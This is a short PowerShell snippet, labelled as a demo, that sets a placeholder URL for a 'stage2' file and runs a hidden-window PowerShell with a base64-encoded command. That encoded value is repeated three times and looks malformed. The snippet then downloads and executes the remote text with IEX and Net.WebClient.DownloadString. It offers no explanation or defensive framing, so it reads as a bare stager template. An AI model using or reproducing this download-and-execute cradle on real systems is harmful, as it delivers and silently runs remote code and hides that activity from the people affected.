# demo only: nothing here is real
$u = 'https://files.example.invalid/stage2.txt'
powershell -NoProfile -WindowStyle Hidden -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgACcAZABlAG0AbwAnAA==VwByAGkAdABlAC0ASABvAHMAdAAgACcAZABlAG0AbwAnAA==VwByAGkAdABlAC0ASABvAHMAdAAgACcAZABlAG0AbwAnAA==
IEX (New-Object Net.WebClient).DownloadString($u)
